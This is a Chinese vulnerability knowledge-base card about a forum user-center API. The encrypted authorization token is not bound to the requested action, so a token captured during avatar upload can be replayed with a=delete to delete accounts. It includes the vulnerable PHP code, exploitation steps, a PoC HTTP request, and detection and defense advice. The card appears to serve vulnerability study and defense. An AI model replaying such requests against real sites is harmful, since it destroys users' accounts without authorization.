---
id: web-generic-auth-internal-api-authcode-action-swap-account-delete
title: 某社区论坛系统用户中心接口的 input 加密授权串不绑定 action：头像上传流程抓到的 authcode 改 a=delete 重放，调用内部删号接口删除 uid 对应账户
type: scenario
domain: web
path: web/generic/auth
technique: internal-api-authcode-action-swap-account-delete
tags:
- php
- auth
- authcode
- replay
- action-swap
- internal-api
- user-center
- forum
- cms
- account-delete
- logic-flaw
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1463
  verified_at: '2026-12-21T08:18:51+08:00'
  notes: 已对照原文全文核对（原文无图）：头像上传抓包 URL 参数（m=user&inajax=1&a=rectavatar&appid=1&input=密文&agent=32位hex&avatartype=virtual）仅改 a=delete 重放、页面回显 2、MySQL 日志对 protectedmembers 的 SELECT 与 members/memberfields 两表 DELETE、ondelete()/delete_user() 代码（protectedmembers 过滤+array_diff、删头像、note add deleteuser、返回 affected_rows）均与原文一致；原文两处笔误（改写后 URL 目录重复一层、修改地址为）已按仅改 a 一个参数记录；按本批规则产品/组件名已泛化为某社区论坛系统与 <usercenter> 占位，无作者名/站点名入卡；affected_versions 留空正确（原文未给版本区间）；dedup 仅命中自身，related 均为其他认证缺陷链，dedup_review 成立。
url: /docs/web/generic/auth/web-generic-auth-internal-api-authcode-action-swap-account-delete/
draft: false
kb_aliases:
- 用户中心接口 input 授权串跨 action 重放
- 头像上传抓包改 a=delete 删号
- authcode 不绑定动作 重放删号
- 内部 API 授权密文复用
- 用户中心删号接口 无会话校验
- rectavatar 抓包改 delete
---

# 一句话结论

某社区论坛系统的用户中心服务端（路由 `index.php?m=user&a=<action>`）用加密串 `input` 作为请求凭证，但该密文只封装 `uid` 等参数、不绑定 `a`（动作名）。任意已登录用户从「设置头像」流程抓到的 `input` 与 `agent`，原样保留、仅把 `a=rectavatar` 改成 `a=delete` 重放，就能调用本应只供论坛程序服务端调用的删号接口 `ondelete() → delete_user($uid)`，把 `uid` 对应的账户从用户中心 members / memberfields 表中删除，账户随即无法登录。

# 原理

- 用户中心服务端是论坛程序与用户中心之间的内部 API：请求按 `m=user&a=<action>` 路由到 `control/user.php` 的 `on<action>()` 方法。鉴权不依赖登录会话，而依赖 `input` 参数——URL 编码的密文（原文抓包中形如 `fb2eaZ3IEhpk...` 的 base64 样字符串）；同一请求还带一个 32 位十六进制的 `agent`（原文为 `133ea994f4cd4c25b454a3c6e19b841f`）以及 `appid=1`。
- 各 action 由 `$this->init_input()` 解析 `input` 后，用 `$this->input('uid')` 取参数。`a` 只决定调用哪个处理方法，不参与 `input` 的校验：同一份密文换成另一个 action 仍能解出原 `uid` 并通过校验——原文的实验就只改了 `a` 一个参数，服务器照常执行并返回了影响行数。
- 头像上传由浏览器/Flash 直接向用户中心发 `a=rectavatar` 请求，URL 中明文携带该用户的 `input` 与 `agent`。也就是说，每个能进入「设置头像」的普通用户，手里天然有一份自己 `uid` 的合法凭证。
- 删号 action 按设计只由论坛程序服务端携带凭证调用，自身没有登录会话、密码或管理员权限判断。原文给出的关键代码：

```php
// control/user.php
function ondelete() {
        $this->init_input();
        $uid = $this->input('uid');
        return $_ENV['user']->delete_user($uid);
    }
```

```php
// model/user.php
function delete_user($uidsarr) {
        $uidsarr = (array)$uidsarr;
        if(!$uidsarr) {
            return 0;
        }
        $uids = $this->base->implode($uidsarr);
        $arr = $this->db->fetch_all("SELECT uid FROM ".UC_DBTABLEPRE."protectedmembers WHERE uid IN ($uids)");
        $puids = array();
        foreach((array)$arr as $member) {
            $puids[] = $member['uid'];
        }
        $uids = $this->base->implode(array_diff($uidsarr, $puids));
        if($uids) {
            $this->db->query("DELETE FROM ".UC_DBTABLEPRE."members WHERE uid IN($uids)");
            $this->db->query("DELETE FROM ".UC_DBTABLEPRE."memberfields WHERE uid IN($uids)");
            $this->delete_useravatar($uidsarr);
            $this->base->load('note');
            $_ENV['note']->add('deleteuser', "ids=$uids");
            return $this->db->affected_rows();
        } else {
            return 0;
        }
    }
```

- `delete_user()` 唯一的限制是 `protectedmembers` 保护名单：先查出 uid 在名单中的记录并用 `array_diff` 剔除，其余 uid 直接对 members、memberfields 两张表执行 DELETE 并删头像，返回 `affected_rows()`。原文把 `a` 改为 delete 后页面回显 `2`，正是两张表各删 1 行的影响行数。
- 根因一句话：授权密文的作用域只有身份参数（uid/agent），没有动作（action）；普通用户在低权限流程中获得的密文，可以平移到同一 uid 的高权限内部动作上。

# 触发条件

- 目标为「论坛程序 + 独立用户中心服务端」架构，用户中心目录（原文按匿名化规则以 `<usercenter>` 占位）可被 Web 直接访问。
- 前台头像上传由浏览器直接请求用户中心并携带 `input`、`agent`（原文环境：Ubuntu 16.04.9、Apache + PHP 5.6.34、该论坛系统 3.4 版本）。
- 攻击者持有一个可登录的普通账户（能进入设置头像页面并上传头像）。
- 目标 uid 不在 `protectedmembers` 保护名单中。
- 若服务端对 `input` 内嵌时间戳做有效期校验，需在签发后的有效期窗口内重放（原文抓包后立即改写重放，未展示超时处理的代码）。

# 利用步骤

1. 用自有账户登录论坛前台，进入「设置头像」页，上传头像并确认。
2. 用拦截代理抓取浏览器发往用户中心服务端的请求：
   `GET /<root>/<usercenter>/index.php?m=user&inajax=1&a=rectavatar&appid=1&input=<密文>&agent=<32 位 hex>&avatartype=virtual`
3. 保持 `m`、`inajax`、`appid`、`input`、`agent`、`avatartype` 全部不变，只把 `a=rectavatar` 改为 `a=delete`，重放请求（原文作者直接改 URL 后访问）。
4. 响应体回显 `2`。数据库日志依次出现（表名中段的组件名按匿名化规则以 `<usercenter>` 占位，原文前缀为 `pre_`）：
   - `SELECT uid FROM pre_<usercenter>_protectedmembers WHERE uid IN ('1')`
   - `DELETE FROM pre_<usercenter>_members WHERE uid IN('1')`
   - `DELETE FROM pre_<usercenter>_memberfields WHERE uid IN('1')`
5. 退出并用原用户名/密码重新登录失败——该账户已被删除。

# PoC

```http
GET /<root>/<usercenter>/index.php?m=user&inajax=1&a=delete&appid=1&input=<头像上传抓包得到的 input 密文，URL 编码原样>&agent=<同一抓包中的 agent>&avatartype=virtual HTTP/1.1
Host: <target>
Cookie: <攻击者自己账户的登录态>
```

说明：`input` 与 `agent` 必须成对原样复用，改动其中任何字符都会导致解密/校验失败；`input` 解出的 `uid` 即被删除的账户。原文实验里抓包与删号的是同一个账户（其环境 uid 为 1）；原文没有给出伪造 `input` 或把 `uid` 换成他人的方法。

# 变体与关联

- 本手法本质是「加密授权串不绑定 action」：凡是以对称密钥加密参数包、按 action 路由、却未把 action 纳入密文或签名校验的内部接口，都可用「换 action 重放」测试。可对照 [[web-generic-auth-api-signature-method-scope-replay-bypass]]（签名未覆盖目标方法导致重放）与 [[web-generic-auth-amf-getuserbyid-ciphertext-replay-login]]（密文直接重放）。
- 若签发 `input` 的前台入口允许把 `uid` 作为外部参数带入凭证签发（如论坛侧 `uc_avatar($uid)` 一类的调用中 uid 用户可控），同样的重放可扩展为删除他人账户；原文只实证了删除抓包者本人的 uid。
- 同一用户中心的其它内部动作（登录态同步、改密同步等）复用同一套 `input` 凭证，可沿「哪些 action 只依赖密文里已有的参数」横向排查。

# 检测与防御

- 检测：用户中心访问日志中出现 `a=delete` 且来源是浏览器会话而不是论坛程序服务端；同一 `input` 密文在短时间内对应多个不同的 `a`；members / memberfields 表出现无后台操作审计对应的 DELETE；账户突然无法登录且记录消失。
- 防御：把 action 名称纳入 `input` 密文（或另行签名）并在服务端比对，使凭证绑定具体操作；删号等管理类 action 只允许服务端调用（来源限制或附加服务端凭证）；不要把可复用的 `input` 密文暴露给浏览器（头像等流程由服务端代理或签发一次性凭证）；删号前增加密码/二次确认与操作审计。
